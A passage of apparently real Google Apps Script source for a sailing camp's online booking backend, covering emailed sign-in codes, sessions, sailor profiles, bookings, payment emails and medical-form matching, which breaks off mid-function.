/* Beyond the Shift: online booking backend (beta).
 *
 * A Google Apps Script bound to the private "BTS Bookings" Google Sheet.
 * The sheet is the database AND the admin view. The website (Cloudflare Pages) calls
 * this script's web-app URL with fetch(POST, text/plain JSON body).
 * Setup steps: apps-script/README.md. Plan: BOOKING-PLAN.md.
 * Runtime: V8. Deploy as Web app → Execute as: Me → Who has access: Anyone.
 */

const TZ = 'Europe/London';
const SESSION_DAYS = 90;
const CODE_MINUTES = 15;
const MAX_CODE_ATTEMPTS = 5;
const MAX_CODE_REQUESTS = 3; // per email per CODE_MINUTES
const MAX_CODES_PER_HOUR = 40; // all emails together
const MAIL_RESERVE = 25; // sign-in codes stop when the MailApp daily quota falls to this, keeping room for booking emails
/* Security review 17 Nov 2026: cap wrong guesses per email across ALL its codes, not just per code.
 * 10 wrong guesses per 6 hours ≈ 40 a day, so guessing a 6-digit code would take ~70 years on average. */
const MAX_FAILS = 10;
const FAIL_WINDOW_SECONDS = 6 * 3600; // CacheService maximum
const CAMPS_CACHE_SECONDS = 60; // public camp list: a flood of page loads reads the sheet at most once a minute
const SESSION_CACHE_SECONDS = 600; // a deleted session row stops working within 10 minutes
/* Optional bot check (Cloudflare Turnstile) before a sign-in code is emailed. Off until the Script Property
 * TURNSTILE_SECRET is set (Project Settings ▸ Script properties). Never put the secret in this file: the repo is public. */
const TURNSTILE_VERIFY = 'https://challenges.cloudflare.com/turnstile/v0/siteverify';

const TABS = {
  Bookings: ['booking_id', 'created', 'parent_email', 'sailor_id', 'sailor_name', 'camp_id', 'camp_title', 'amount', 'late_fee_applied', 'reference', 'payment_due', 'status', 'admin_notes'],
  Camps: ['camp_id', 'title', 'start', 'end', 'venue', 'price', 'ref_code', 'booking_deadline', 'late_fee', 'capacity', 'open', 'signups_offline', 'second_group', 'waitlist', 'notes_password'],
  Parents: ['email', 'name', 'phone', 'emergency_name', 'emergency_phone', 'created'],
  Sailors: ['sailor_id', 'parent_email', 'first_name', 'surname', 'dob', 'rig', 'sail_number', 'club', 'image_consent', 'show_on_list', 'medical_date', 'created'],
  Settings: ['key', 'value', 'notes'],
  Codes: ['email', 'code_hash', 'expires', 'attempts'],
  Sessions: ['token_hash', 'email', 'expires', 'created'],
  /* Website questions (4 Dec 2026, Kai): every contact form on the site lands here, with the page it was sent from. */
  Contacts: ['created', 'name', 'email', 'phone', 'wants_call', 'topic', 'interests', 'message', 'source', 'page', 'section', 'came_from', 'status', 'notes'],
  /* news = Y only if they ticked the separate camp news box (news_at = when). Never send camp news to anyone else on this tab. */
  /* Deadline reminders (14 Dec 2026): people who asked the calendar to email them before deadlines. lists = ev:<event>,rig:<n> */
  Reminders: ['email', 'lists', 'status', 'created', 'updated', 'last_sent', 'sent_count', 'page', 'token', 'news', 'news_at'],
  Manual: ['parent_name', 'parent_email', 'parent_phone', 'sailor_first_name', 'sailor_surname', 'rig', 'camp_id', 'sent', 'references', 'notes'],
};
/* Payment rule (James, 11 Nov 2026): payment is due 7 days after booking or 7 days before the camp starts,
 * whichever is sooner. Booking inside the final 7 days adds the camp's late_fee (£20) and payment is due straight away. */
const PAY_DAYS = 7;
/* The spreadsheet that holds the booking tabs: Kai's "Autumn Training Series" sheet (James, 11 Nov 2026).
 * Blank = the sheet this script is opened from, or a new "BTS Bookings" sheet made by setup().
 * The owner of this script (James) needs edit access to it. */
const BOOKINGS_SHEET_ID = '1cB40dfU56JunGSR18VKJZGjuG0RsuolWuCDS0fu516A';

/* Tab names in the spreadsheet. They must not clash with Kai's existing tabs (he already has a "Bookings" tab). */
const SHEET_NAMES = {
  Bookings: 'Online bookings', Camps: 'Online camps', Parents: 'Parents', Sailors: 'Sailors',
  Settings: 'Booking settings', Codes: 'Sign-in codes', Sessions: 'Sign-in sessions', Manual: 'Manual bookings',
  Contacts: 'Website contacts', Reminders: 'Deadline reminders',
};
const STATUSES = ['Awaiting payment', 'Paid', 'Confirmed', 'Waitlist', 'Cancelled'];
const ACTIVE = s => s !== 'Cancelled';

/* ---------------- Web entry points ---------------- */

function doGet() {
  return json_({ ok: true, service: 'BTS bookings (beta)' });
}

function doPost(e) {
  let out;
  try {
    const req = JSON.parse((e && e.postData && e.postData.contents) || '{}');
    const fn = ACTIONS[req.action];
    if (!fn) fail_('Unknown request.');
    out = { ok: true, data: fn(req) };
  } catch (err) {
    if (!err.user) console.error(err && err.stack || err);
    out = { ok: false, code: err.code || '', error: err.user ? err.message : 'Something went wrong. Please try again, or use the booking form.' };
  }
  return json_(out);
}

const ACTIONS = {
  /* Public */
  camps: () => publicCamps_(),
  contact: req => contact_(req),
  remindJoin: req => remindJoin_(req),
  remindGet: req => remindGet_(req.t),
  remindSave: req => remindSave_(req.t, req.lists, req.news),
  requestCode: req => requestCode_(req.email, req.human),
  verifyCode: req => verifyCode_(req.email, req.code),

  /* Signed in */
  me: req => me_(auth_(req)),
  saveProfile: req => saveProfile_(auth_(req), req.profile || {}),
  saveSailor: req => saveSailor_(auth_(req), req.sailor || {}),
  deleteSailor: req => deleteSailor_(auth_(req), req.sailor_id),
  book: req => book_(auth_(req), req.camp_id, req.sailor_ids || []),
  whoIsGoing: req => whoIsGoing_(auth_(req), req.camp_id),
  campNotes: req => campNotes_(auth_(req), req.camp_id),
  signOut: req => signOut_(req.token),

  /* Coaches only (Booking settings, master_emails). Both only read: nothing can be changed for another family. */
  families: req => { master_(req); return families_(); },
  viewAs: req => { master_(req); return viewAs_(req.email); },
};

/* ---------------- Sign-in (emailed 6-digit code) ---------------- */

function requestCode_(email, human) {
  email = cleanEmail_(email);
  const cache = CacheService.getScriptCache();
  const key = 'req:' + email;
  const count = Number(cache.get(key) || 0);
  if (count >= MAX_CODE_REQUESTS) fail_('Too many codes requested. Please wait 15 minutes and try again.');
  /* Bot check before anything is counted, so a script without a valid token can't use up the hourly cap
   * below and lock real parents out of signing in. */
  checkHuman_(human);
  /* Global cap so nobody can drain the MailApp daily quota with many addresses (booking emails need it too). */
  const hourKey = 'req:all:' + Utilities.formatDate(new Date(), TZ, 'yyyyMMddHH');
  const hourCount = Number(cache.get(hourKey) || 0);
  if (hourCount >= MAX_CODES_PER_HOUR || MailApp.getRemainingDailyQuota() <= MAIL_RESERVE) {
    fail_('Too many people are trying to book! Please try again later, or use the booking form.', 'BUSY');
  }
  cache.put(hourKey, String(hourCount + 1), 3600);
  cache.put(key, String(count + 1), CODE_MINUTES * 60);

  const code = String(parseInt(Utilities.getUuid().replace(/-/g, '').slice(0, 12), 16) % 1000000).padStart(6, '0');
  withLock_(() => {
    rows_('Codes').filter(r => r.email === email).reverse().forEach(r => deleteRow_('Codes', r._row));
    append_('Codes', { email, code_hash: hash_(email + ':' + code), expires: addMinutes_(new Date(), CODE_MINUTES), attempts: 0 });
  });

  const s = settings_();
  sendMail_(email, `Your Beyond the Shift sign-in code: ${code}`,
    emailWrap_(`<p>Your sign-in code is:</p>
      <p style="font-size:28px;font-weight:700;letter-spacing:6px;margin:12px 0">${code}</p>
      <p>It works for ${CODE_MINUTES} minutes. If you didn't ask for this, you can ignore this email.</p>`, s), s);
  return { sent: true };
}

function verifyCode_(email, code) {
  email = cleanEmail_(email);
  code = String(code || '').replace(/\D/g, '');
  const cache = CacheService.getScriptCache();
  const failKey = 'fail:' + email;
  return withLock_(() => {
    const fails = Number(cache.get(failKey) || 0);
    if (fails >= MAX_FAILS) fail_('Too many wrong codes for this email, so sign-in is paused for a few hours to keep the account safe. Please use the booking form or get in touch.', 'BUSY');
    const row = rows_('Codes').find(r => r.email === email);
    if (!row || new Date(row.expires) < new Date()) fail_('That code has expired. Please request a new one.');
    if (Number(row.attempts) >= MAX_CODE_ATTEMPTS) fail_('Too many attempts. Please request a new code.');
    if (hash_(email + ':' + code) !== row.code_hash) {
      update_('Codes', row._row, { attempts: Number(row.attempts) + 1 });
      cache.put(failKey, String(fails + 1), FAIL_WINDOW_SECONDS);
      fail_('That code is not right. Please check the email and try again.');
    }
    cache.remove(failKey);
    deleteRow_('Codes', row._row);

    const token = Utilities.getUuid() + Utilities.getUuid();
    append_('Sessions', { token_hash: hash_(token), email, expires: addMinutes_(new Date(), SESSION_DAYS * 1440), created: new Date() });
    if (!rows_('Parents').some(p => p.email === email)) append_('Parents', { email, created: new Date() });
    return { token, email };
  });
}

function auth_(req) {
  if (!req.token) fail_('Please sign in again.', 'AUTH');
  const h = hash_(String(req.token));
  /* Cached for a few minutes so each signed-in click doesn't re-read the whole Sessions tab. */
  const cache = CacheService.getScriptCache();
  const hit = cache.get('sess:' + h);
  let s = hit ? JSON.parse(hit) : null;
  if (!s) {
    const row = rows_('Sessions').find(r => r.token_hash === h);
    if (row) {
      s = { email: row.email, expires: new Date(row.expires).getTime() };
      cache.put('sess:' + h, JSON.stringify(s), SESSION_CACHE_SECONDS);
    }
  }
  if (!s || !(s.expires > Date.now())) fail_('Please sign in again.', 'AUTH');
  return s.email;
}

function signOut_(token) {
  if (!token) return { signedOut: true };
  const h = hash_(String(token));
  CacheService.getScriptCache().remove('sess:' + h);
  withLock_(() => rows_('Sessions').filter(r => r.token_hash === h).reverse().forEach(r => deleteRow_('Sessions', r._row)));
  return { signedOut: true };
}

/* ---------------- Account data ---------------- */

function me_(email) {
  const s = settings_();
  const parent = rows_('Parents').find(p => p.email === email) || { email };
  const sailors = rows_('Sailors').filter(r => r.parent_email === email);
  const camps = byId_(rows_('Camps'), 'camp_id');
  const bookings = rows_('Bookings').filter(b => b.parent_email === email)
    .sort((a, b) => new Date(b.created) - new Date(a.created))
    .map(b => {
      const c = camps[b.camp_id] || {};
      return {
        booking_id: b.booking_id, created: iso_(b.created), sailor_id: b.sailor_id, sailor_name: b.sailor_name,
        camp_id: b.camp_id, camp_title: b.camp_title, start: iso_(c.start), end: iso_(c.end), venue: c.venue || '',
        amount: Number(b.amount), late_fee_applied: yes_(b.late_fee_applied), reference: b.reference, payment_due: iso_(b.payment_due), status: b.status,
      };
    });
  return {
    master: isMaster_(email, s),
    profile: pick_(parent, ['email', 'name', 'phone', 'emergency_name', 'emergency_phone']),
    sailors: sailors.map(x => Object.assign(sailorOut_(x, s), { medical_link: medicalLink_(x, email, s) })),
    bookings,
    bank: bank_(s),
    medical_form_url: s.medical_form_url || '',
    payment_note: s.payment_note || '',
  };
}

function saveProfile_(email, p) {
  const data = {
    name: text_(p.name, 80, 'Your name'),
    phone: text_(p.phone, 30, 'Phone number'),
    emergency_name: text_(p.emergency_name, 80, 'Emergency contact name'),
    emergency_phone: text_(p.emergency_phone, 30, 'Emergency contact phone'),
  };
  withLock_(() => {
    const row = rows_('Parents').find(r => r.email === email);
    if (row) update_('Parents', row._row, data);
    else append_('Parents', Object.assign({ email, created: new Date() }, data));
  });
  return me_(email);
}

function saveSailor_(email, x) {
  const rig = String(x.rig || '');
  if (!['4', '6', '7'].includes(rig)) fail_('Please choose a rig (ILCA 4, 6 or 7).');
  const data = {
    first_name: text_(x.first_name, 40, "Sailor's first name"),
    surname: text_(x.surname, 40, "Sailor's surname"),
    dob: text_(x.dob, 10, 'Date of birth'),
    rig,
    sail_number: text_(x.sail_number, 12),
    club: text_(x.club, 60),
    show_on_list: x.show_on_list ? 'Y' : 'N',
  };
  if (!/^\d{4}-\d{2}-\d{2}$/.test(data.dob)) fail_('Please enter the date of birth.');
  withLock_(() => {
    if (x.sailor_id) {
      const row = rows_('Sailors').find(r => r.sailor_id === x.sailor_id && r.parent_email === email);
      if (!row) fail_('Sailor not found.');
      update_('Sailors', row._row, data);
    } else {
      append_('Sailors', Object.assign({ sailor_id: 'S' + shortId_(), parent_email: email, created: new Date() }, data));
    }
  });
  return me_(email);
}

function deleteSailor_(email, id) {
  withLock_(() => {
    const row = rows_('Sailors').find(r => r.sailor_id === id && r.parent_email === email);
    if (!row) fail_('Sailor not found.');
    if (rows_('Bookings').some(b => b.sailor_id === id && ACTIVE(b.status))) fail_('This sailor has bookings, so they cannot be removed. Please get in touch.');
    deleteRow_('Sailors', row._row);
  });
  return me_(email);
}

/* ---------------- Coach view (30 Dec 2026) ----------------
 * An account listed in Booking settings, master_emails, sees every family on My bookings and can open any of them as the
 * parent sees it. Checked here on every request, so the page alone can't unlock it. Blank or missing = nobody.
 * Kept apart from notify_emails: getting booking alerts must not by itself open every family's details. */
function isMaster_(email, s) {
  return String(s.master_emails || '').toLowerCase().split(/[,;\s]+/).filter(Boolean).indexOf(String(email).toLowerCase()) > -1;
}
function master_(req) {
  const email = auth_(req);
  if (!isMaster_(email, settings_())) fail_('Only the coaches can see this.', 'NOT_MASTER');
  return email;
}

function lastSignIns_() {
  const last = {};
  rows_('Sessions').forEach(r => { const t = new Date(r.created).getTime(); if (t && !(last[r.email] > t)) last[r.email] = t; });
  return last;
}

function families_() {
  const s = settings_();
  const camps = byId_(rows_('Camps'), 'camp_id');
  const last = lastSignIns_();
  const map = {};
  const fam = email => map[email] || (map[email] = { email, name: '', phone: '', details_done: false, last_sign_in: last[email] ? iso_(new Date(last[email])) : '', sailors: [], bookings: [] });
  rows_('Parents').filter(p => p.email).forEach(p => Object.assign(fam(p.email), {
    name: String(p.name || ''), phone: String(p.phone || ''), details_done: !!(p.name && p.phone && p.emergency_phone) }));
  rows_('Sailors').filter(x => x.parent_email).forEach(x => fam(x.parent_email).sailors.push({
    sailor_id: x.sailor_id, name: `${x.first_name} ${x.surname}`, rig: String(x.rig), medical_done: medicalDone_(x, s) }));
  rows_('Bookings').filter(b => b.parent_email).forEach(b => {
    const c = camps[b.camp_id] || {};
    fam(b.parent_email).bookings.push({ sailor_id: b.sailor_id, sailor_name: b.sailor_name, camp_title: b.camp_title,
      start: iso_(c.start), end: iso_(c.end), amount: Number(b.amount), payment_due: iso_(b.payment_due), status: b.status });
  });
  return { families: Object.keys(map).map(k => map[k]) };
}

/* me = exactly what that parent's own page gets. coach = the extra lines only James and Kai see. */
function viewAs_(email) {
  email = cleanEmail_(email);
  const parent = rows_('Parents').find(p => p.email === email);
  const bookings = rows_('Bookings').filter(b => b.parent_email === email);
  if (!parent && !bookings.length && !rows_('Sailors').some(x => x.parent_email === email)) fail_('No family with that email.');
  const me = me_(email);
  me.master = false;
  const last = lastSignIns_()[email];
  return { me, coach: {
    joined: parent ? iso_(parent.created) : '',
    last_sign_in: last ? iso_(new Date(last)) : '',
    bookings: bookings.map(b => ({ sailor_name: b.sailor_name, camp_title: b.camp_title, created: iso_(b.created), status: b.status, admin_notes: String(b.admin_notes || '') })),
  } };
}

/* ---------------- Camps and booking ---------------- */

function publicCamps_() {
  /* Public and needs no sign-in, so it's the easiest request to flood: serve it from the cache for a minute.
   * A booking clears the cache at once; edits made by hand in the Camps tab show within CAMPS_CACHE_SECONDS. */
  const cache = CacheService.getScriptCache();
  const hit = cache.get('camps');
  if (hit) return JSON.parse(hit);
  const bookings = rows_('Bookings');
  const today = startOfDay_(new Date());
  const list = rows_('Camps')
    .filter(c => c.camp_id && yes_(c.open) && new Date(c.end) >= today)
    .sort((a, b) => new Date(a.start) - new Date(b.start))
    .map(c => campOut_(c, bookings));
  try { cache.put('camps', JSON.stringify(list), CAMPS_CACHE_SECONDS); } catch (err) { /* over 100 KB: skip caching */ }
  return list;
}

function book_(email, campId, sailorIds) {
  if (!Array.isArray(sailorIds) || !sailorIds.length) fail_('Please choose at least one sailor.');
  const s = settings_();
  const result = withLock_(() => {
    const camp = rows_('Camps').find(c => c.camp_id === campId);
    if (!camp || !yes_(camp.open)) fail_('Sorry, this camp is not open for online booking.');
    if (startOfDay_(new Date(camp.start)) <= startOfDay_(new Date())) fail_('Sorry, this camp has already started.');
    const parent = rows_('Parents').find(p => p.email === email);
    if (!parent || !parent.name || !parent.phone || !parent.emergency_phone) fail_('Please complete your contact and emergency details first.');

    const sailors = rows_('Sailors').filter(r => r.parent_email === email);
    let bookings = rows_('Bookings');
    /* Validate every sailor before writing anything, so a bad id never leaves half a booking with no email. */
    const ids = [...new Set(sailorIds.map(String))];
    if (ids.length > 10) fail_('Please book up to 10 sailors at a time.');
    const chosen = ids.map(id => {
      const sailor = sailors.find(x => x.sailor_id === id);
      if (!sailor) fail_('Sailor not found. Please refresh the page and try again.');
      const name = `${sailor.first_name} ${sailor.surname}`;
      if (bookings.some(b => b.camp_id === campId && b.sailor_id === id && ACTIVE(b.status))) fail_(`${name} is already booked on this camp.`);
      return { id, sailor, name };
    });
    const created = [];
    chosen.forEach(({ id, sailor, name }) => {
      const left = placesLeft_(camp, bookings);
      const t = terms_(camp, new Date());
      const fee = t.fee;
      const b = {
        booking_id: 'B' + shortId_(), created: new Date(), parent_email: email, sailor_id: id, sailor_name: name,
        camp_id: campId, camp_title: camp.title, amount: Number(camp.price || 0) + fee, late_fee_applied: fee ? 'Y' : 'N',
        reference: reference_(camp, sailor, bookings), payment_due: t.due,
        status: left > 0 ? 'Awaiting payment' : 'Waitlist', admin_notes: '',
      };
      append_('Bookings', b);
      bookings = bookings.concat([b]);
      created.push(b);
    });
    return { camp, parent, sailors, created };
  });
  CacheService.getScriptCache().remove('camps'); // places left changed

  try { sendBookingEmails_(result, s); } catch (err) { console.error('Booking email failed', err); }
  return {
    bookings: result.created.map(b => ({ booking_id: b.booking_id, sailor_name: b.sailor_name, amount: b.amount, late_fee_applied: b.late_fee_applied === 'Y', reference: b.reference, status: b.status, payment_due: iso_(b.payment_due) })),
    bank: bank_(s),
    me: me_(email),
  };
}

/* Camp Reports on the camp page (camps/report.js): a signed-in parent with a booking on this camp gets the camp's
 * notes password (Camps tab, notes_password column), so the report opens without typing it. Everyone else types it
 * from the camp WhatsApp group. Blank column = nothing returned. (James, 20 Dec 2026) */
function campNotes_(email, campId) {
  const camp = rows_('Camps').find(c => c.camp_id === campId);
  if (!camp) fail_('Camp not found.');
  const booked = rows_('Bookings').some(b => b.camp_id === campId && b.parent_email === email && ACTIVE(b.status));
  /* Coaches (Settings notify_emails) can open every camp's reports without a booking. */
  const coaches = String(settings_().notify_emails || '').toLowerCase().split(/[,;\s]+/);
  if (!booked && coaches.indexOf(String(email).toLowerCase()) < 0) fail_('No booking on this camp.', 'NOT_BOOKED');
  return { password: String(camp.notes_password || '') };
}

function whoIsGoing_(email, campId) {
  const camp = rows_('Camps').find(c => c.camp_id === campId);
  if (!camp) fail_('Camp not found.');
  const bookings = rows_('Bookings').filter(b => b.camp_id === campId && ACTIVE(b.status) && b.status !== 'Waitlist');
  const sailors = byId_(rows_('Sailors'), 'sailor_id');
  const list = bookings.map(b => sailors[b.sailor_id]).filter(x => x && yes_(x.show_on_list))
    .map(x => ({ name: `${x.first_name} ${String(x.surname).charAt(0)}.`, club: x.club || '', rig: x.rig }));
  /* Sailors booked by the Google Form / WhatsApp (signups_offline) never gave consent to show their names,
   * so they count as mystery sailors (James, 15 Nov). Only the number reaches the page. */
  const offline = Number(camp.signups_offline) || 0;
  return { camp: campOut_(camp, rows_('Bookings')), booked: bookings.length + offline, listed: list };
}

/* Places left, same rule as the live site (James, 15 Nov 2026; live script.js placesLeft):
 * count down from 6 until 4 sailors are in (a group can run), then hold at "2 places left".
 * Sailors counted = signups_offline (booked via the Google Form / WhatsApp, typed in by hand) + online bookings.
 * second_group = Y shows "Second group forming". waitlist = Y shows "Waiting list only" and new bookings go in as Waitlist.
 * capacity = a number (James, 24 Dec 2026) caps the camp: the real places left are shown, and once that many
 * sailors are in, new bookings go in as Waitlist. Blank = no cap, the rule above. */
function capacity_(camp) { const c = Math.floor(Number(camp.capacity)); return c > 0 ? c : 0; }
function placesLeft_(camp, bookings) {
  if (yes_(camp.waitlist)) return 0;
  const online = bookings.filter(b => b.camp_id === camp.camp_id && ACTIVE(b.status) && b.status !== 'Waitlist').length;
  const n = (Number(camp.signups_offline) || 0) + online;
  const cap = capacity_(camp);
  if (cap) return Math.max(0, cap - n);
  return n < 4 ? 6 - n : 2;
}
function placesLabel_(camp, left) {
  if (yes_(camp.waitlist) || left === 0) return 'Waiting list only';
  if (yes_(camp.second_group)) return 'Second group forming';
  return `${left} ${left === 1 ? 'place' : 'places'} left`;
}

/* Reference: "BTS XMAS26 SMITH", max 18 characters (UK Faster Payments). Siblings on one camp get an initial.
   The surname is shortened to make room for the suffix, so a long surname never truncates the initial away
   (e.g. "BTS XMAS26 WILLIAJ" for a second Williamson, not a duplicate that falls through to a random code). */
function reference_(camp, sailor, bookings) {
  const sur = String(sailor.surname).toUpperCase().replace(/[^A-Z]/g, '');
  const ini = String(sailor.first_name).toUpperCase().replace(/[^A-Z]/g, '').charAt(0);
  const base = `BTS ${String(camp.ref_code || camp.camp_id).toUpperCase()} `.slice(0, 14);
  const room = 18 - base.length;
  const fit = suf => (base + sur.slice(0, Math.max(0, room - suf.length)) + suf).trim();
  const taken = new Set(bookings.filter(b => b.camp_id === camp.camp_id).map(b => b.reference));
  const options = [fit(''), fit(ini), fit(ini + shortId_().slice(0, 2))];
  for (const ref of options) if (!taken.has(ref)) return ref;
  return (base + shortId_()).slice(0, 18);
}

/* ---------------- Emails ---------------- */

function sendBookingEmails_({ camp, parent, sailors, created }, s, testTo) {
  const bank = bank_(s);
  const bankMissing = !bank.account_name || !bank.sort_code || !bank.account_number;
  const needsForm = created.map(b => sailors.find(x => x.sailor_id === b.sailor_id)).filter(x => x && !medicalDone_(x, s));
  const lines = created.map(b => `<tr>
      <td style="padding:6px 12px 6px 0"><strong>${esc_(b.sailor_name)}</strong>${b.status === 'Waitlist' ? ' (waitlist)' : ''}</td>
      <td style="padding:6px 12px 6px 0">£${b.amount}${b.late_fee_applied === 'Y' ? ` (includes £${Number(camp.late_fee || 0)} late booking fee)` : ''}</td>
      <td style="padding:6px 0">Reference: <strong>${esc_(b.reference)}</strong></td></tr>`).join('');
  const total = created.filter(b => b.status !== 'Waitlist').reduce((t, b) => t + Number(b.amount), 0);
  const dueDate = created[0] && created[0].payment_due;
  const due = dueDate ? (iso_(dueDate) === iso_(new Date()) ? 'today' : niceDate_(dueDate)) : '';
  const formBlock = needsForm.length ? `<div style="background:#fff4e5;border-radius:8px;padding:12px 16px;margin:16px 0">
      <strong>Medical &amp; image release form needed</strong> for ${needsForm.map(x => esc_(x.first_name)).join(' and ')} this season.<br>
      ${needsForm.map(x => `<a href="${esc_(medicalLink_(x, parent.email, s))}">Complete the form for ${esc_(x.first_name)}</a>`).join('<br>')}
    </div>` : '';
  const waitOnly = total === 0;

  const html = emailWrap_(`
    <p>Hi ${esc_(String(parent.name || '').split(' ')[0] || 'there')},</p>
    <p>Thanks for booking <strong>${esc_(camp.title)}</strong>: ${niceDate_(camp.start)} to ${niceDate_(camp.end)}, ${esc_(camp.venue)}.</p>
    <table style="border-collapse:collapse;margin:8px 0">${lines}</table>
    ${waitOnly ? '<p>The camp is currently full, so you are on the <strong>waitlist</strong>. We will be in touch if a place comes up. Please don’t pay yet.</p>' : `
    <h3 style="margin:20px 0 6px">How to pay</h3>
    <p>Please pay <strong>£${total}</strong> by bank transfer${due ? ` <strong>by ${due}</strong>` : ''}, using the reference${created.length > 1 ? 's' : ''} above (one payment per sailor).</p>
    <p style="background:#f2f6f9;border-radius:8px;padding:12px 16px;line-height:1.7">
      Account name: <strong>${esc_(bank.account_name)}</strong><br>
      Sort code: <strong>${esc_(bank.sort_code)}</strong><br>
      Account number: <strong>${esc_(bank.account_number)}</strong></p>
    ${s.payment_note ? `<p>${esc_(s.payment_note)}</p>` : ''}`}
    ${formBlock}
    <p>Once your payment arrives, James or Kai will be in touch personally to confirm your place.</p>
    <p>You can see all your bookings at any time: <a href="${esc_((s.site_url || '') + 'account/')}">My bookings</a>.</p>`, s);

  const subject = `Booking received: ${camp.title} (${created.map(b => b.reference).join(', ')})`;
  /* Test run: the parent email goes only to testTo, marked TEST, and no admin copy is sent. */
  if (testTo) { sendMail_(testTo, '[TEST] ' + subject, html, s); return; }
  sendMail_(parent.email, subject, html, s);

  const adminHtml = `${bankMissing ? '<p style="color:#b00020"><strong>Bank details are blank in Booking settings, so this parent got no bank details. Please send them by hand.</strong></p>' : ''}<p>New booking (online beta)</p><p><strong>${esc_(camp.title)}</strong>: ${niceDate_(camp.start)} to ${niceDate_(camp.end)}, ${esc_(camp.venue)}</p><ul>${created.map(b => `<li>${esc_(b.sailor_name)}: £${b.amount}, ${esc_(b.reference)}, ${b.status}</li>`).join('')}</ul>
      <p>Parent: ${esc_(parent.name)}, ${esc_(parent.email)}, ${esc_(parent.phone)}</p>
      <p>Medical form outstanding: ${needsForm.length ? needsForm.map(x => esc_(x.first_name)).join(', ') : 'none'}</p>
      <p>Reply to this email to reach the parent directly.</p>
      <p><a href="${ss_().getUrl()}">Open the bookings sheet</a></p>`;
  notifyAdmins_(s, `New booking: ${camp.title}, ${created.map(b => b.sailor_name).join(', ')}`, adminHtml, parent.email);
}

function emailWrap_(inner, s) {
  return `<div style="font-family:Arial,Helvetica,sans-serif;font-size:15px;color:#13202b;max-width:560px">
    <p style="font-weight:700;font-size:17px;margin:0 0 4px">Beyond the Shift</p>
    <p style="display:inline-block;background:#e6f4f1;color:#0b5c4f;border-radius:999px;padding:2px 10px;font-size:12px;margin:0 0 16px">Online booking: beta</p>
    ${inner}
    <hr style="border:none;border-top:1px solid #dde3e8;margin:24px 0 12px">
    <p style="font-size:12px;color:#5b6b78">Online booking is new and still in beta. If anything looks wrong, just reply to this email.</p></div>`;
}

function sendMail_(to, subject, htmlBody, s) {
  const opts = { to, subject, htmlBody, name: s.sender_name || 'Beyond the Shift' };
  if (s.reply_to) opts.replyTo = s.reply_to;
  MailApp.sendEmail(opts);
}

/* ---------------- Medical & image release form ---------------- */
/* James's own Google Form ("Sailors full name", emergency contact, medical details, one "Please confirm the following"
 * checkbox that includes photo/video consent). Its answers stay in the form; the site only records WHEN it was done
 * and whether consent was confirmed. It reaches us in either of two ways (both handled by onMedicalSubmit):
 *   a) medical_form_id set in Booking settings -> setup() puts a submit trigger on the FORM itself (no need to change
 *      where the form saves its responses), and syncMedical() can read past responses;
 *   b) the form linked to this spreadsheet -> the spreadsheet submit trigger, tab named medical_tab.
 * There are two forms (30 Dec 2026): medical_form_id and "Medical and Image Release Form #2" (medical_form_id_2). Both are
 * watched and read the same way. #2 was worded for the sailor themselves until 30 Dec 2026, then changed to match the
 * first ("my child"), so its older answers gave no parent permission: see FORM2_REWORDED. */
const MED_NAME_ENTRY = 'entry.1504912846'; // "Sailors full name" in James's form, for the prefilled link

function medicalDone_(sailor, s) {
  if (!sailor.medical_date) return false;
  const start = s.season_start ? new Date(s.season_start) : new Date(0);
  return new Date(sailor.medical_date) >= start;
}

/* Prefilled Google Form link (sailor's full name filled in). medical_prefill_url may contain {email} and {sailor}. */
function medicalLink_(sailor, email, s) {
  const name = encodeURIComponent(`${sailor.first_name} ${sailor.surname}`);
  if (s.medical_prefill_url) return s.medical_prefill_url.replace('{email}', encodeURIComponent(email)).replace('{sailor}', name);
  const base = s.medical_form_url || '';
  if (!base) return '';
  return base + (base.includes('?') ? '&' : '?') + `usp=pp_url&${MED_NAME_ENTRY}=${name}`;
}

/* Turns either trigger's event, or a FormResponse, into { name, email, consent, when }. */
function medicalAnswers_(e, s) {
  const qName = s.medical_q_sailor || 'Sailors full name';
  const consentOk = v => /yes/i.test(String(v));
  const resp = e && e.response ? e.response : (e && e.getItemResponses ? e : null);
  if (resp) {
    let name = '', consent = false;
    resp.getItemResponses().forEach(ir => {
      const t = ir.getItem().getTitle(), v = ir.getResponse();
      if (norm_(t) === norm_(qName) || (!name && /sailor/i.test(t) && /name/i.test(t))) name = String(v);
      // Consent lives in James's "Please confirm the following" tick boxes (one option covers photo/video), or a photo question.
      if (/photo|video|image/i.test(t)) consent = [].concat(v).some(consentOk);
      else if (/confirm/i.test(t)) consent = consent || [].concat(v).some(x => /photo|video|image/i.test(String(x)) && !/\b(no|not|never|except|without)\b|don.?t/i.test(String(x)));
    });
    let email = '';
    try { email = resp.getRespondentEmail() || ''; } catch (err) { /* the form does not collect emails */ }
    return { name, email: email.toLowerCase(), consent, when: resp.getTimestamp() };
  }
  const nv = (e && e.namedValues) || {};
  const keys = Object.keys(nv);
  const get = k => String((nv[k] || [''])[0] || '').trim();
  const nameKey = keys.find(k => norm_(k) === norm_(qName)) || keys.find(k => /sailor/i.test(k) && /name/i.test(k));
  const emailKey = keys.find(k => /^email address$/i.test(k.trim())) || keys.find(k => norm_(k) === norm_(s.medical_q_email || ''));
  const consentKey = keys.find(k => /photo|video|image/i.test(k));
  const confirmKey = keys.find(k => /confirm/i.test(k));
  const confirmed = confirmKey ? /photo|video|image/i.test(get(confirmKey)) : false;
  return { name: nameKey ? get(nameKey) : '', email: emailKey ? get(emailKey).toLowerCase() : '',
    consent: consentKey ? consentOk(get(consentKey)) : confirmed, when: new Date() };
}

/* Finds the sailor a response belongs to. With an email (form collects emails) only that family is searched;
 * otherwise the full name must match exactly one sailor, so we never tick the wrong child. */
function medicalMatch_(a, sailors) {
  const n = norm_(a.name);
  if (!n) return null;
  const pool = a.email ? sailors.filter(x => x.parent_email === a.email) : sailors;
  let m = pool.filter(x => norm_(`${x.first_name} ${x.surname}`) === n);
  if (!m.length && a.email) m = pool.filter(x => norm_(x.first_name) === n || n.startsWith(norm_(x.first_name)));
  if (!m.length && a.email && pool.length === 1) m = pool;
  return m.length === 1 ? m[0] : null;
}

/* Records one response. Returns the matched sailor or null. Sends the receipt email the first time this season
 * (never when noEmails is set). */
function recordMedical_(a, s, sailors, quiet, noEmails) {
  const x = medicalMatch_(a, sailors);
  if (!x) {
    console.warn('Medical form: no single sailor matched', a.name, a.email);
    if (!quiet) notifyAdmins_(s, `Medical form not matched: ${a.name || '(no name)'}`,
      `<p>A medical &amp; image release form came in for <strong>${esc_(a.name)}</strong>, but it didn't match exactly one sailor in the Sailors tab.</p>
